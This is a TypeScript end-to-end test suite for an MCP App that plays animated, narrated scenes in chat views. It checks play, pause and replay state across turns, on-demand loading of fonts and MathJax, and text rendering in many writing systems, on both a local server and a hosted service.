let hosted: Promise<Stack> | undefined;
let people = 0;

function hostedStack(): Promise<Stack> {
  hosted ??= stack();
  return hosted;
}

after(async () => {
  await (await hosted?.catch(() => null))?.server.close();
});

/**
 * The hosted service, as claude.ai reaches it: a 2026-protocol client,
 * signed in, with no MCP session, whose calls name the explainer the
 * first readout gave, and whose views' calls name the one scene_show
 * gave them.
 */
async function hostedBackend(refusing = false): Promise<Backend> {
  const s = await hostedStack();
  // Someone new each time, with stories of their own.
  const { client } = await person(
    s,
    `ada-${++people}@example.com`,
    true,
    "claude-ai",
  );
  // The host honors the origins the resource declares, as claude.ai
  // does, and they answer as the site would; or, `refusing`, it lets
  // the view reach nothing, as a host may.
  const host = await hostPage(
    await viewResource(client),
    (params) => client.callTool(params),
    { width: 1000, height: 1300 },
    refusing ? undefined : (url) => s.fetch(url),
  );
  let session: string | undefined;
  const named = () => (session === undefined ? {} : { session });
  return backend(
    host,
    async () => {
      const r = await hostedCall(client, "scene_show", named());
      assert.equal(r.isError, false, r.text);
      session = r.structured?.["session"] as string;
      return { content: r.content, structuredContent: r.structured };
    },
    async (b) => {
      const r = await hostedCall(client, "scene_beat", { ...b, ...named() });
      assert.equal(r.isError, false, r.text);
    },
    () => playsOf((p) => client.callTool(p), session ?? ""),
    // What this test's views reported: the stack's log is every test's.
    () =>
      Promise.resolve(
        JSON.stringify(
          s.server
            .getLogs()
            .filter(
              (l) =>
                session !== undefined &&
                JSON.stringify(l).includes(`view ${session}: `),
            ),
        ),
      ),
    async () => {
      await host.close();
      await client.close();
    },
  );
}

/** Presses a view's play button, whatever it says. */
const pressPlay = (view: Frame) =>
  view.click('.transport button[aria-label$="(space)"]');

/** Plays the view, wherever it waits for Play, until it draws more than `n` paths. */
async function playUntil(view: Frame, n: number): Promise<void> {
  const deadline = Date.now() + STATE_MS;
  while ((await view.locator("svg.stage path").count()) <= n) {
    assert.ok(Date.now() < deadline, `never more than ${n} paths drawn`);
    if (
      (await view.locator('.transport button[aria-label^="Play"]').count()) > 0
    ) {
      await pressPlay(view);
    }
    await new Promise((r) => setTimeout(r, 250));
  }
}

for (const [where, open] of [
  ["the local server", localBackend],
  ["the hosted service", hostedBackend],
] as const) {
  void suite(
    `MCP App play state, on ${where}`,
    { skip: where === "the hosted service" && !built && "run pnpm build" },
    () => {
      void test("a view opened before its turns, waiting for the click sound needs, plays every turn that came meanwhile", async () => {
        // The first report: b1 played, then the view stopped instead of
        // going on to b2, which was there, and said Replay.
        const b = await open();
        // No view in the conversation has had a click of its own.
        await b.host.page.addInitScript(autoplayPolicy);
        await b.host.page.addInitScript(watchButtons);
        try {
          // claude.ai shows the view as soon as scene_show answers.
          const view = await b.host.mount("reply", await b.show());
          await view.waitForSelector(".reply-empty.alone");
          await b.beat(dotBeat("a", -3, 8));
          await view.waitForSelector(".start");
          const one = await positionOf(view);
          await b.beat(dotBeat("b", 0, 8));
          // The view has the second turn before the click.
          await view.waitForFunction(
            (n) =>
              Number(
                document
                  .querySelector(".scrubber [role=slider]")
                  ?.getAttribute("aria-valuemax"),
              ) > n,
            one,
          );
          await view.click(".start");
          const log = await b.until("ended b2");
          assert.deepEqual(log, ["play b1", "ended b1", "play b2", "ended b2"]);
          // Replay only at the end of both, never between them.
          const buttons = await buttonsOf(view);
          assert.equal(
            buttons.indexOf("Replay (space)"),
            buttons.length - 1,
            buttons.join(", "),
          );
          assert.deepEqual(b.host.errors, []);
        } finally {
          await b.close();
        }
      });

      void test("the view gets its fonts apart from its page, and MathJax only with a formula", async () => {
        // The page carries neither: the hosted view fetches them from
        // the site its resource declares, and a local one, whose host
        // lets it reach nothing, asks through the host.
        const b = await open();
        const way =
          where === "the hosted service" ? "from the site" : "through the host";
        try {
          const view = await b.host.mount("reply", await b.show());
          await b.beat(dotBeat("a", -3, 4));
          await untilDrawn(view, 0);
          const before = await b.chunks();
          assert.ok(
            before.some((l) =>
              new RegExp(
                `^chunk fonts-[0-9a-f]{16}\\.bin ${way} in \\d+ ms`,
              ).test(l),
            ),
            before.join("\n"),
          );
          assert.ok(
            !before.some((l) => l.includes("math-")),
            before.join("\n"),
          );

          await b.beat({
            script: [
              { say: "Euler's identity." },
              {
                add: {
                  id: "f",
                  use: "Math",
                  props: { tex: "e^{i\\pi} + 1 = 0", size: 1 },
                },
              },
            ],
          });
          // The formula is drawn once MathJax has come.
          const deadline = Date.now() + STATE_MS;
          let after = await b.chunks();
          while (!after.some((l) => l.includes("math-"))) {
            assert.ok(Date.now() < deadline, after.join("\n"));
            await new Promise((r) => setTimeout(r, 250));
            after = await b.chunks();
          }
          assert.ok(
            after.some((l) =>
              new RegExp(
                `^chunk math-[0-9a-f]{16}\\.js ${way} in \\d+ ms`,
              ).test(l),
            ),
            after.join("\n"),
          );
          assert.ok(
            !after.some((l) => l.includes("chunk drawing")),
            after.join("\n"),
          );

          // A beat that brings in a drawing has its code come the same
          // way, and is drawn once it has (#244).
          const before2 = await view.locator("svg.stage path").count();
          await b.beat({
            script: [
              { say: "And an earthworm." },
              {
                add: { id: "worm", use: "Annelid", place: { at: "bottom" } },
              },
            ],
          });
          while (
            !after.some((l) =>
              new RegExp(
                `^chunk drawingannelid-[0-9a-f]{16}\\.js ${way} in \\d+ ms`,
              ).test(l),
            )
          ) {
            assert.ok(Date.now() < deadline + STATE_MS, after.join("\n"));
            await new Promise((r) => setTimeout(r, 250));
            after = await b.chunks();
          }
          await playUntil(view, before2);
          assert.ok(!after.some((l) => / did not /.test(l)), after.join("\n"));
          assert.deepEqual(b.host.errors, []);
          assert.deepEqual(b.host.violations, []);
        } finally {
          await b.close();
        }
      });

      void test("turns go on within a view and into the follow-up's view, and leaving mid-play pauses nothing", async () => {
        // The second report: the follow-up's view showed a Play over
        // the scene instead of playing. Here the browser lets sound
        // start, so nothing waits for a click.
        const b = await open();
        await b.host.page.addInitScript(watchButtons);
        try {
          const one = await b.host.mount("reply-1", await b.show());
          // b1 talks on until b2 has come.
          await b.beat(longBeat("a", -5));
          await b.until("play b1");
          const b1Ends = await endOfOutlasting(one);
          // Away and back while b1 plays: it plays on.
          await leaveAndReturn(one);
          await b.beat(dotBeat("b", -2, 6));
          assert.ok(
            !(await b.plays()).includes("ended b1"),
            "b2 came during b1",
          );
          // b1's last seconds play, if leaving left it playing, and go on
          // into b2.
          await playOnFromNear(one, b1Ends);
          await b.until("ended b2");
          // The follow-up: a new view, which plays its turn by itself.
          const two = await b.host.mount("reply-2", await b.show());
          await two.waitForSelector(".reply-empty.over");
          await b.beat(dotBeat("c", 1, 6));
          const log = await b.until("ended b3");
          assert.deepEqual(log, [
            "play b1",
            "ended b1",
            "play b2",
            "ended b2",
            "play b3",
            "ended b3",
          ]);
          for (const view of [one, two]) {
            const buttons = await buttonsOf(view);
            assert.ok(
              !buttons.includes("the Play overlay"),
              buttons.join(", "),
            );
            // Replay at the end of what each view has, and only there.
            const replay = buttons.indexOf("Replay (space)");
            assert.ok(replay === buttons.length - 1, buttons.join(", "));
          }
          // The first reply is over: its view, at its end, replays.
          await one.waitForSelector(
            '.transport button[aria-label="Replay (space)"]',
          );
          assert.deepEqual(b.host.errors, []);
        } finally {
          await b.close();
        }
      });

      void test("left at the end, the next turn waits for Play, which plays it rather than starting over", async () => {
        // The third report: the player reached its end, a new beat came,
        // and Play restarted the video instead of going on.
        const b = await open();
        await b.host.page.addInitScript(watchButtons);
        try {
          const view = await b.host.mount("reply", await b.show());
          await b.beat(dotBeat("a", -3, 4));
          await b.until("ended b1");
          // At the end of everything it has: Replay, at once.
          await view.waitForSelector(
            '.transport button[aria-label="Replay (space)"]',
            { timeout: 3000 },
          );
          // The user leaves at the end, and is back before the next turn.
          await leaveAndReturn(view);
          await b.beat(dotBeat("b", 0, 4));
          // It came, and waits: a Play over the scene, and Play below.
          await view.waitForSelector(".start");
          await view.waitForSelector(
            '.transport button[aria-label="Play (space)"]',
            { timeout: 3000 },
          );
          assert.ok(!(await b.plays()).includes("play b2"));
          await pressPlay(view);
          const log = await b.until("ended b2");
          // b2 played; b1 did not play again.
          assert.deepEqual(log, ["play b1", "ended b1", "play b2", "ended b2"]);
          // Replay at each end, Play once the next turn came.
          const buttons = await buttonsOf(view);
          const first = buttons.indexOf("Replay (space)");
          assert.ok(
            first >= 0 &&
              buttons.indexOf("Play (space)", first) > first &&
              buttons.at(-1) === "Replay (space)",
            buttons.join(", "),
          );
          assert.deepEqual(b.host.errors, []);
        } finally {
          await b.close();
        }
      });

      void test("at the end of the conversation's last reply, the button is Replay at once, and Play when a beat comes", async () => {
        // The user's report: at the end there was only a Play that did
        // nothing, and Replay never came. The last reply's view waits
        // for more until the next reply begins, which may be never. At
        // the end of everything it has, the button is Replay, at once;
        // a beat that comes turns it back into Play.
        const b = await open();
        await b.host.page.addInitScript(watchButtons);
        const replay = '.transport button[aria-label="Replay (space)"]';
        try {
          const view = await b.host.mount("reply", await b.show());
          await b.beat(dotBeat("a", -3, 4));
          await b.until("ended b1");
          await view.waitForSelector(replay, { timeout: 3000 });
          await view.locator(replay).press("Enter");
          // It plays b1 again (its last play now comes after its end),
          // and through to its end once more, where it is Replay again.
          const seen: string[][] = [];
          for (const by = Date.now() + STATE_MS; Date.now() < by;) {
            const log = await b.plays();
            seen.push(log);
            if (
              seen.some((l) => l[0] === "ended b1") &&
              log.at(-1) === "ended b1"
            ) {
              break;
            }
            await new Promise((r) => setTimeout(r, 250));
          }
          assert.ok(
            seen.some((l) => l[0] === "ended b1") &&
              seen.at(-1)?.at(-1) === "ended b1",
            JSON.stringify(seen.at(-1)),
          );
          await view.waitForSelector(replay, { timeout: 3000 });
          // The user leaves and comes back, so the next beat waits: Play.
          await leaveAndReturn(view);
          await b.beat(dotBeat("b", 0, 4));
          await view.waitForSelector(
            '.transport button[aria-label="Play (space)"]',
          );
          await pressPlay(view);
          await b.until("ended b2");
          await view.waitForSelector(replay, { timeout: 3000 });
          assert.deepEqual(b.host.errors, []);
        } finally {
          await b.close();
        }
      });

      void test("a pause in one view holds the next view, which opens where the user paused", async () => {
        const b = await open();
        await b.host.page.addInitScript(watchButtons);
        try {
          const one = await b.host.mount("reply-1", await b.show());
          // b1 talks on for as long as the pause takes to be made and seen.
          await b.beat(longBeat("a", -3));
          await b.until("play b1");
          const b1Ends = await endOfOutlasting(one);
          await one.waitForSelector(
            '.transport button[aria-label="Pause (space)"]',
          );
          // Paused well into the turn.
          await one.waitForFunction(
            () =>
              Number(
                document
                  .querySelector(".scrubber [role=slider]")
                  ?.getAttribute("aria-valuenow"),
              ) > 0.6,
          );
          await pressPlay(one);
          await one.waitForSelector(
            '.transport button[aria-label="Play (space)"]',
          );
          const paused = await drawnPositionOf(one);
          assert.ok(paused > 0.5, String(paused));
          // The follow-up's view opens where the user paused, not at
          // its own start, and its turn waits for Play.
          const two = await b.host.mount("reply-2", await b.show());
          await b.beat(dotBeat("b", 0, 4));
          await two.waitForFunction(
            () =>
              Number(
                document
                  .querySelector(".scrubber [role=slider]")
                  ?.getAttribute("aria-valuemax"),
              ) > 0,
          );
          // The view decides as its turn arrives: settled, it offers
          // Play, and nothing of b2 has played.
          await settled(two);
          assert.equal(
            await two
              .locator('.transport button[aria-label="Play (space)"]')
              .count(),
            1,
            "b2 waits for Play",
          );
          assert.ok(!(await b.plays()).includes("play b2"), "b2 waits");
          assert.ok(
            Math.abs((await positionOf(two)) - paused) < 0.2,
            `${await positionOf(two)} is not ${paused}`,
          );
          // Play there goes on from that moment, and through b1's end
          // into b2.
          await pressPlay(two);
          await two.waitForFunction(
            (from) =>
              Number(
                document
                  .querySelector(".scrubber [role=slider]")
                  ?.getAttribute("aria-valuenow"),
              ) > from,
            paused,
          );
          const on = await positionOf(two);
          assert.ok(on < b1Ends / 2, `${on} goes on from ${paused}, in b1`);
          await playOnFromNear(two, b1Ends);
          const log = await b.until("ended b2");
          assert.deepEqual(log.slice(-4), [
            "play b1",
            "ended b1",
            "play b2",
            "ended b2",
          ]);
          assert.deepEqual(b.host.errors, []);
        } finally {
          await b.close();
        }
      });
    },
  );
}

void suite(
  "MCP App on the hosted service, where the host refuses the site",
  { skip: !built && "run pnpm build" },
  () => {
    void test("the view gets its fonts and MathJax through the host instead", async () => {
      const b = await hostedBackend(true);
      try {
        const view = await b.host.mount("reply", await b.show());
        await b.beat({
          script: [
            { say: "Euler's identity." },
            {
              add: {
                id: "f",
                use: "Math",
                props: { tex: "e^{i\\pi} + 1 = 0", size: 1 },
              },
            },
          ],
        });
        await untilDrawn(view, 0);
        const deadline = Date.now() + STATE_MS;
        let lines = await b.chunks();
        while (!lines.some((l) => / math-.* through the host in /.test(l))) {
          assert.ok(Date.now() < deadline, lines.join("\n"));
          await new Promise((r) => setTimeout(r, 250));
          lines = await b.chunks();
        }
        // The site was tried once, and refused by the host's policy.
        assert.ok(
          lines.some((l) => /^chunk fonts-.* through the host in /.test(l)),
          lines.join("\n"),
        );
        assert.equal(
          lines.filter((l) => /the site did not serve it/.test(l)).length,
          1,
          lines.join("\n"),
        );
        assert.deepEqual(b.host.errors, []);
      } finally {
        await b.close();
      }
    });
  },
);

/** The families of the script fonts' chunks a view's log says it loaded. */
function scriptChunksIn(lines: readonly string[]): string[] {
  return [
    ...new Set(
      lines.flatMap((l) => {
        const family = /^chunk ([a-z]+\d*)-[0-9a-f]{16}\.bin /.exec(l)?.[1];
        return family === undefined || family === "fonts" ? [] : [family];
      }),
    ),
  ].sort();
}

/** The scripts' fonts the scripts story needs at least, by chunk. */
const NEEDED = [
  "arabic",
  "cuneiform",
  "devanagari",
  "hanzi",
  "hangul",
  "hebrew",
  "hieroglyphs",
  "kana",
  "malayalam",
  "phoenician",
  "tamil",
];

/**
 * Keeps the audio contexts each page makes, for shownBy to say whether
 * they run: a view starts by itself, and its clock counts, only with one
 * that does.
 */
function keepAudioContexts(): void {
  const contexts: AudioContext[] = [];
  (window as unknown as { audioContexts: AudioContext[] }).audioContexts =
    contexts;
  window.AudioContext = class extends window.AudioContext {
    constructor(options?: AudioContextOptions) {
      super(options);
      contexts.push(this);
    }
  };
}

/**
 * What a view shows, for a failure to say: its state and status, its
 * button and caption, whether it asks for a click, the state of its
 * audio, and how much it has drawn. A view stuck under load showed
 * nothing of why (2026-12-12), and one waiting for sound nothing of the
 * sound (2026-12-17).
 */
function shownBy(view: Frame): Promise<string> {
  return view
    .evaluate(() =>
      JSON.stringify({
        state: document.body.dataset.state,
        status: document.querySelector(".status")?.textContent ?? null,
        button:
          document
            .querySelector(".transport button[aria-label$='(space)']")
            ?.getAttribute("aria-label") ?? null,
        start: document.querySelector(".start") !== null,
        note: document.querySelector(".start-note")?.textContent ?? null,
        empty: document.querySelector(".reply-empty")?.textContent ?? null,
        caption: document.querySelector(".caption")?.textContent ?? null,
        at: document
          .querySelector(".scrubber [role=slider]")
          ?.getAttribute("aria-valuetext"),
        audio: (
          window as unknown as { audioContexts?: AudioContext[] }
        ).audioContexts?.map(
          (c) => `${c.state} at ${c.currentTime.toFixed(2)} s`,
        ),
        paths: document.querySelectorAll("svg.stage path").length,
      }),
    )
    .catch((e: unknown) => `(unreadable: ${String(e)})`)
    .then((shown) => {
      const now = Date.now();
      const waiting = [...unanswered.values()].map(
        (c) => `${c.name} for ${((now - c.since) / 1000).toFixed(1)} s`,
      );
      return `${shown}; tool calls unanswered: ${waiting.length === 0 ? "none" : waiting.join(", ")}`;
    });
}

/**
 * Plays a view that waits on Play, and leaves one that started by
 * itself, for a test of something else: a view starts by itself only
 * where the browser's audio starts, which a runner's may not. A test of
 * the start itself waits for it, and presses nothing. The press is the
 * browser's own, not a script's `click()`: where the audio never runs,
 * only a person's press has the story play on in silence.
 */
async function played(view: Frame): Promise<void> {
  const deadline = Date.now() + STATE_MS;
  const label = () =>
    view.evaluate(
      () =>
        document
          .querySelector('.transport button[aria-label$="(space)"]')
          ?.getAttribute("aria-label") ?? "",
    );
  let last: unknown;
  while (true) {
    const now = await label();
    if (now !== "" && !now.startsWith("Play")) {
      return;
    }
    if (Date.now() > deadline) {
      throw new Error(`never played: ${await shownBy(view)}`, { cause: last });
    }
    // It may start by itself meanwhile, and then there is no Play to press.
    await view
      .click('.transport button[aria-label^="Play"]', { timeout: 1000 })
      .then(() =>
        view.waitForFunction(
          () =>
            document.querySelector('.transport button[aria-label^="Play"]') ===
            null,
          undefined,
          { timeout: 5000 },
        ),
      )
      .catch((err: unknown) => {
        last = err;
      });
  }
}

/**
 * Waits for a view to draw more than `paths` paths, and fails saying
 * what it shows instead.
 */
async function untilDrawn(view: Frame, paths: number): Promise<void> {
  try {
    await view.waitForFunction(
      (n) => document.querySelectorAll("svg.stage path").length > n,
      paths,
    );
  } catch (err) {
    throw new Error(`never drew ${paths} paths: ${await shownBy(view)}`, {
      cause: err,
    });
  }
}

/**
 * Waits for a view to caption `line`, watched every frame, so a line
 * shown only for a moment is never missed between looks. A view waiting
 * on Play is started, and one that came to its end first plays again.
 */
async function untilCaption(view: Frame, line: string): Promise<void> {
  try {
    await view.waitForFunction(
      (l) => {
        if (document.querySelector(".caption")?.textContent === l) {
          return true;
        }
        const button = document.querySelector<HTMLButtonElement>(
          '.transport button[aria-label$="(space)"]',
        );
        const label = button?.getAttribute("aria-label") ?? "";
        if (label.startsWith("Play") || label.startsWith("Replay")) {
          button?.click();
        }
        return false;
      },
      line,
      { polling: "raf", timeout: STATE_MS },
    );
  } catch (err) {
    const shown = await view.evaluate(
      () => document.querySelector(".caption")?.textContent ?? null,
    );
    throw new Error(
      `"${line}" never captioned; "${shown}": ${await shownBy(view)}`,
      { cause: err },
    );
  }
}

/**
 * Text in every script, in the in-chat view (#208): each script's
 * fonts come as a chunk through the host, or from the site, only once
 * the story draws from them, and a story in English loads none.
 */
async function scriptsInTheView(
  b: Pick<Backend, "host" | "show" | "beat" | "chunks">,
  shot: (name: string) => string,
): Promise<void> {
  const view = await b.host.mount("reply", await b.show());
  await b.beat(dotBeat("a", -3, 4));
  await untilDrawn(view, 0);
  assert.deepEqual(scriptChunksIn(await b.chunks()), [], "an English story");
  const scripts = await b.host.mount("scripts", await b.show());
  await b.beat(SCRIPTS_BEAT);
  const deadline = Date.now() + STATE_MS;
  let loaded = scriptChunksIn(await b.chunks());
  while (!NEEDED.every((f) => loaded.includes(f))) {
    assert.ok(Date.now() < deadline, loaded.join(", "));
    await new Promise((r) => setTimeout(r, 250));
    loaded = scriptChunksIn(await b.chunks());
  }
  const allowed = new Set<string>([...SCRIPT_CHUNKS, "latin9"]);
  assert.deepEqual(
    loaded.filter((f) => !allowed.has(f)),
    [],
    `fonts of scripts the story does not use: ${loaded.join(", ")}`,
  );
  await played(scripts);
  await untilDrawn(scripts, 200);
  for (const [name, line] of Object.entries(SCRIPT_LINES)) {
    await untilCaption(scripts, line);
    await scripts.evaluate(() => document.fonts.ready);
    await settled(scripts);
    await scripts.locator("body").screenshot({ path: shot(name) });
  }
  const lines = await b.chunks();
  assert.ok(!lines.some((l) => / did not /.test(l)), lines.join("\n"));
  assert.deepEqual(pageErrors(b.host.errors), []);
  assert.deepEqual(b.host.violations, []);
}

void suite("text in every script, in the in-chat view", () => {
  for (const engine of ["chromium", "webkit"] as const) {
    void test(`on the local server, through the host: ${engine}`, async () => {
      const app = await appHost(
        `scripts-${engine}`,
        { width: 1000, height: 1300 },
        undefined,
        { engine },
      );
      try {
        await scriptsInTheView(
          {
            host: app,
            show: () => app.call("scene_show"),
            beat: async (b) => {
              await app.call("scene_beat", b);
            },
            chunks: async () =>
              [
                ...(
                  await fs
                    .readFile(path.join(app.home, "logs", "server.log"), "utf8")
                    .catch(() => "")
                ).matchAll(/chunk [^"\\\n]+/g),
              ].map((m) => m[0]),
          },
          (name) => app.shot(`app-${engine}-${name}.png`),
        );
      } finally {
        await app.close();
      }
    });
  }

  void test(
    "on the hosted service, from the site",
    { skip: !built && "run pnpm build" },
    async () => {
      const b = await hostedBackend();
      const out =
        process.env.VIZMODE_E2E_OUT ?? (await tempDir("vizmode-scripts-"));
      try {
        await scriptsInTheView(b, (name) =>
          path.join(out, `app-hosted-${name}.png`),
        );
      } finally {
        await b.close();
      }
    },
  );
});
